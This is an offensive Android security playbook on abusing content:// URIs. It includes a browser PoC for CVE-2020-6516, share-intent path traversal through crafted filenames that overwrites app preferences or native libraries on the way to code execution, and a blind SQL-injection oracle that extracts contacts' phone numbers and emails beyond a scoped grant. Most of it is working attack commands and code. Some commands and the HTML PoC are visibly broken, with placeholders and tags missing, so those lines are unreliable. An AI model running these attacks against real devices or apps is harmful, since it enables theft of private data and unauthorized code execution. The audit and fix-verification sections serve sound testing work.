# Content Protocol Exploitation on Android

Operational playbook for abusing the `content://` protocol: provider enumeration, browser/WebView loads, URI grants, share/import chains, and scoped-grant SQL injection. For generic provider enumeration, SQLi, path traversal, and permission issues in general, see the "Exploiting Content Providers and Intent Injection" playbook.

---

## Enumerate Media Store Entries

**When to use:** You need a baseline inventory of indexed media before testing exports, or you need a `_id` to build a `content://` URI for a browser or WebView load.

**Preconditions:** `adb` shell access; shell UID has read access to MediaStore on the target build. Some vendors restrict `content` for shell on Android 14+.

1. List every indexed external file:

```
adb shell content query --uri content://media/external/file
```

2. Reduce output to identifier and on-disk path:

```
adb shell content query --uri content://media/external/file --projection _id,_data
```

3. Filter the listing to files belonging to a target application (adjust the pattern):

```
adb shell content query --uri content://media/external/file --projection _id,_data | grep -i "com.example.victim"
```

4. For internal volume as well:

```
adb shell content query --uri content://media/internal/file --projection _id,_data
```

| Field | Use |
|---|---|
| `_id` | Row identifier used in `content://media/external/file/<id>` |
| `_data` | Legacy absolute path (absent or redacted under scoped storage) |
| `mime_type` | Content type used when inserting or re-querying |

Note: content providers live in per-provider private namespaces; a provider is only reachable through its own `content://` URI. Authorities come from the app manifest (`AndroidManifest.xml` `<provider android:authorities=...>`) or from framework source.

---

## Insert a Controlled File into Media Store

**When to use:** You need a file whose content you control to be reachable by a `content://` URI, to test browser/WAP loads or SOP behaviour.

**Preconditions:** Shell UID with write access to `/sdcard`; MediaStore insert allowed for shell on the build under test.

1. Write the payload to shared storage:

```
adb shell 'cd /sdcard && echo "Hello, world!" > test.txt'
```

2. Insert the entry and bind path and MIME type:

```
adb shell content insert --uri content://media/external/file \
  --bind _data:s:/storage/emulated/0/test.txt \
  --bind mime_type:s:text/plain
```

3. Resolve the new identifier:

```
adb shell content query --uri content://media/external/file \
  --projection _id,_data | grep test.txt
# Output: Row: 283 _id=747, _data=/storage/emulated/0/test.txt
```

4. The resulting URI is `content://media/external/file/747`.

---

## Load a content:// URI in the Browser

**When to use:** You suspect the app (or an embedded browser component) will render an attacker-supplied `content://` URL; you want to confirm a browser will fetch and display provider data.

**Preconditions:** A browser on the device (Chrome or vendor equivalent) that resolves `content://`; the file inserted above.

1. Compose the URL from the resolved identifier:

```
content://media/external/file/747
```

2. Enter it in the browser address bar, or launch it from a shell:

```
adb shell am start -a android.intent.action.VIEW -d "content://media/external/file/747"
```

3. If the browser must be Chrome specifically:

```
adb shell am start -n com.android.chrome/com.google.android.apps.chrome.Main -a android.intent.action.VIEW -d "content://media/external/file/747"
```

4. Observe whether the browser renders the file contents or refuses the scheme.

---

## Same-Origin-Policy Bypass via content:// (CVE-2020-6516)

**When to use:** Historic check or when auditing a custom browser, embedded WebView, or SDK proxy Activity that may load attacker-controlled `content://` or `intent:` URLs.

**Preconditions / unpatched condition:** Chrome for Android **before 86.0.4240.198** (fix landed in 86.0.4240.198 / 87 stable). Only devices on **Android < 10** are relevant, because scoped storage limits what MediaStore exposes. Patched builds reject the cross-`content://` read.

**Vulnerable behaviour:** Chrome treats `content://` as a local scheme, where each local-scheme URL is its own origin. The bug let script running from a `content://` document read other `content://` resources, i.e. cross-file read within MediaStore.

1. Host the PoC as an HTML file under `/sdcard` and insert it into MediaStore as in the previous technique.
2. Use the following document:

```html
PoC

function poc()
{
var xhr = new XMLHttpRequest();

xhr.onreadystatechange = function()
{
if(this.readyState == 4)
{
if(this.status == 200 || this.status == 0)
{
alert(xhr.response);
}
}
}

xhr.open("GET", "content://media/external/file/747");
xhr.send();
}
```

3. Load the inserted document through `content://media/external/file/<id>` in the browser; the alert should contain the target file's contents on vulnerable builds.
4. Interpret a null/failed response on a modern build as patched, not as a dead end — continue with the WebView sink triage below.

**Residual risk even when patched:** if a custom browser, WebView, or SDK proxy Activity can be pushed to load attacker-controlled `content://` or `intent:` URLs, the same outcome (cross-app scripting, data exfiltration, URI-grant abuse) may still be reachable through that component.

---

## Recon the content:// Attack Surface

**When to use:** First action on any app whose providers, share flows, or WebViews you cannot yet map.

**Preconditions:** `adb` shell access.

1. Enumerate exported providers and authorities:

```
adb shell dumpsys activity providers | grep -i
```

2. Query the structured provider root:

```
adb shell content query --uri content:// /
```

3. Dump raw bytes from stream-oriented providers:

```
adb shell 'content read --uri content:// / ' > loot.bin
```

4. Ask a provider for the advertised MIME type:

```
adb shell content gettype --uri content:// /
```

5. Invoke provider-defined custom methods:

```
adb shell content call --uri content:// --method --arg
```

6. For each hit, substitute the concrete authority/path:

```
adb shell content query --uri content://com.example.victim.provider/table
adb shell content gettype --uri content://com.example.victim.provider/table/1
adb shell content read --uri content://com.example.victim.provider/file/1 > out.bin
```

7. Build a table of findings before chaining:

| Authority | Exported | Reads | Writes | Grant needed | Notes |
|---|---|---|---|---|---|
| `com.example.victim.provider` | yes | `/table` | — | none | shell UID only, retest in-app |

**Mandatory retest:** `adb shell content ...` executes as the shell UID, which frequently has broader access than a third-party app. Re-verify every interesting finding from a normal app context (Drozer module, or a small probe APK) before concluding a third-party app can reach the same data.

---

## Share-Target / Dirty-Stream Chains

**When to use:** The app accepts `ACTION_SEND`, `ACTION_SEND_MULTIPLE`, import dialogs, or deep-link helpers that copy an incoming `content://` stream into app-private storage.

**Preconditions:** An exported or deep-link-reachable share/import Activity in the victim app; a way to hand it a `content://` stream (attacker app with a `FileProvider`, or a crafted intent).

1. Locate candidate sinks in source:

```
rg -n "ACTION_SEND|ACTION_SEND_MULTIPLE|EXTRA_STREAM|OpenableColumns.DISPLAY_NAME|getLastPathSegment|openInputStream|openFileDescriptor|FileOutputStream|cacheDir|filesDir" -g '*.java' -g '*.kt' .
```

2. Identify where the destination filename comes from. If it is provider-controlled (`OpenableColumns.DISPLAY_NAME`, `Uri.getLastPathSegment()`, a `Content-Disposition` name), the flow is a traversal/overwrite primitive.

3. Build a malicious provider in the attacker app that reports a crafted display name:

```
../../shared_prefs/victim_settings.xml
```

or, for a native/config overwrite:

```
../../lib/arm64-v8a/libconfig.so
```

4. Deliver it via the share intent:

```
adb shell am start -a android.intent.action.SEND \
  -t application/octet-stream \
  --eu android.intent.extra.STREAM "content://com.attacker.picker/traverse" \
  --es android.intent.extra.TITLE "import"
```

5. Confirm overwrite: check file size/timestamp of the target inside the victim app's private storage (run the victim, then compare):

```
adb shell run-as com.example.victim ls -l shared_prefs/
```

6. Escalate the overwrite to code execution when the victim later loads the overwritten file as config, database, plugin, or native library.

**Chain priority:**

| Target type | Why |
|---|---|
| Exported / deep-link-reachable share or import Activity | Entry point for attacker-supplied stream |
| Code copying incoming stream into `cacheDir`/`filesDir` | Where traversal lands |
| App that later auto-loads `shared_prefs`, plugin folders, app-private libs | Turns overwrite into execution |
| Helper validating only the `content://` scheme, not authority/path/name | Missing checks = exploitable |

---

## WebView / Browser Sink Triage

**When to use:** The app mixes attacker-controlled navigation with a WebView, or reparses URLs into Intents.

**Preconditions:** WebView with `setAllowContentAccess` enabled (default true on `WebSettings`), or a browser-like component forwarding URLs.

1. Find sinks:

```
rg -n "loadUrl\(|loadDataWithBaseURL\(|setAllowContentAccess\(|setJavaScriptEnabled\(|shouldOverrideUrlLoading\(|Intent.parseUri\(" -g '*.java' -g '*.kt' .
```

2. Test `content://` payloads alongside `https://` and custom-scheme payloads:

```
adb shell am start -a android.intent.action.VIEW -d "content://media/external/file/747"
adb shell am start -a android.intent.action.VIEW -d "content://com.example.victim.provider/table"
```

3. If the URL is reparsed into an Intent, hand off to the Intent Injection playbook.
4. If the sink is an embedded browser, review the WebView Attacks playbook.

**Checklist:**

| Property | Value tested | Result |
|---|---|---|
| `setAllowContentAccess` | true/false | |
| `setJavaScriptEnabled` | true/false | |
| `shouldOverrideUrlLoading` | returns true/false | |
| `Intent.parseUri` | reachable from external data | |

---

## Document / Tree URIs and Long-Lived Grants

**When to use:** You need persistence across app restarts or reboots, or the victim app uses the Storage Access Framework.

**Preconditions:** Target app uses `ACTION_OPEN_DOCUMENT` / `ACTION_OPEN_DOCUMENT_TREE` and calls `takePersistableUriPermission()`.

1. Enumerate document provider authorities:

```
adb shell dumpsys activity providers | grep -i documents
adb shell content query --uri content://com.android.externalstorage.documents/root
```

2. List tree nodes:

```
adb shell content query --uri content://com.android.externalstorage.documents/tree/primary%3ADownload --projection _id,_data
```

3. Reference a document by its document id:

```
adb shell content read --uri "content://com.android.externalstorage.documents/document/primary%3ADownload%2Ftest.txt"
```

4. Check whether the grant survives restart (victim app must hold the persisted grant):

```
adb shell dumpsys package com.example.victim | grep -i uri
adb shell dumpsys activity grants | grep -i content
```

5. Prefer document/tree URIs over plain MediaStore paths when chaining an exported proxy Activity or an intent-redirection bug — a persisted grant outlives the initiating interaction.

---

## Scoped URI Grant as SQL-Injection Carrier

**When to use:** A narrow read grant passes provider URI authorization, but the provider lets caller-controlled selection strings escape the authorized row set. Symptom: querying an unauthorized URI throws `SecurityException`, yet the *granted* URI returns data outside its scope.

**Preconditions / affected build:** Android 17 Contacts Provider (`ContactsProvider2`), **CVE-2026-28576**. The strict validation is gated by compat change `484953293`, annotated `@EnabledAfter(targetSdkVersion = Build.VERSION_CODES.BAKLAVA)`. Any app with `targetSdkVersion <= 36` stays on the permissive path. Requires the attacker to hold a picker-issued grant for one contact (no `READ_CONTACTS`).

**Why the bypass works:** `setStrict(true)` blocks unbalanced clause breakouts, but a syntactically balanced scalar subquery remains valid. Strict grammar would have rejected the nested `SELECT`, but strict grammar is off by default on `SQLiteQueryBuilder` and was only enabled for new-target callers.

1. Obtain the granted URI and confirm the baseline row count:

```
adb shell content query --uri content://com.android.contacts/data --projection _id
```

2. Build a boolean probe in the probe app (granted URI = the single contact row the picker issued):

```java
String probe = "1 AND (SELECT substr(data1,3,1) FROM data " +
"WHERE mimetype_id=(SELECT _id FROM mimetypes WHERE mimetype=" +
"'vnd.android.cursor.item/phone_v2') " +
"ORDER BY _id LIMIT 1 OFFSET 0)='5'";
try (Cursor c = getContentResolver().query(
grantedUri, new String[]{"_id"}, probe, null, null)) {
boolean match = c != null && c.getCount() > 0;
}
```

3. Interpret the oracle:

| Condition | Meaning |
|---|---|
| cursor non-empty (`getCount() > 0`) | guess correct → row returned |
| cursor empty | guess wrong → row filtered out |

4. Extract the value: hold `substr(data1,3,1)` fixed, vary the guessed character over the alphabet; then advance the offset to the next character position; repeat until the field is recovered.
5. Enumerate rows with `LIMIT 1 OFFSET k` over increasing `k`.
6. Pivot to other fields by changing the selected column and the `mimetype` filter (e.g. `vnd.android.cursor.item/email_v2`, `note`, `name`).
7. Speed up large-alphabet fields with a binary search on `unicode(substr(...))` instead of brute-force guessing.
8. Reveal the assembled query when SQLite errors surface — request an intentionally invalid column:

```
adb shell content query --uri content://com.android.contacts/data --projection nope_column
```

9. Record from the revealed SQL: the view name, table aliases, the provider-added grant predicate, and the position of the caller-controlled input — then craft the balanced subquery around that structure.

**Review guidance (source audit):**

```
rg -n "@ChangeId|@EnabledAfter|CompatChanges\.isChangeEnabled|Binder\.getCallingUid\(\)|setStrictGrammar|setStrictColumns" -g '*.java' -g '*.kt' .
```

| Check | Question |
|---|---|
| Change gate | Which caller UID decides strict mode? |
| `setStrictColumns` / `setStrictGrammar` | Enabled for *every* untrusted caller, or only for new-target apps? |
| `Binder.getCallingUid()` | Does the provider validate the caller at all? |
| Target SDK spread | Do old `targetSdkVersion` values remain in the field? |

**Verify the fix on a test build** by enabling the compat change for the probe package:

```
adb shell am compat enable 484953293 com.example.probe
```

With strict grammar active, the nested `SELECT` fails with `IllegalArgumentException` before SQLite executes it — confirming the gate is the only thing that was missing.

---

## Cross-Technique Chaining

| Entry primitive | Chain to | Outcome |
|---|---|---|
| MediaStore insert + `content://` URI | Browser / WebView load | Cross-app read, SOP-adjacent script execution |
| Share-target `ACTION_SEND` with hostile filename | `shared_prefs` / plugin / native lib overwrite | Config tampering → code execution |
| Exported proxy Activity or intent redirection | Document/tree URI grant | Long-lived access to user documents |
| Picker-issued narrow contact grant | Scoped-grant SQL injection | Data beyond granted scope without permission |
| `content://` → `Intent.parseUri` | Intent injection | Reaching non-exported components |

**Final verification step for every chain:** reproduce it from a normal app context (probe APK / Drozer) with the attacker-controlled URI, not from `adb shell`, because shell UID privileges differ from third-party app privileges.
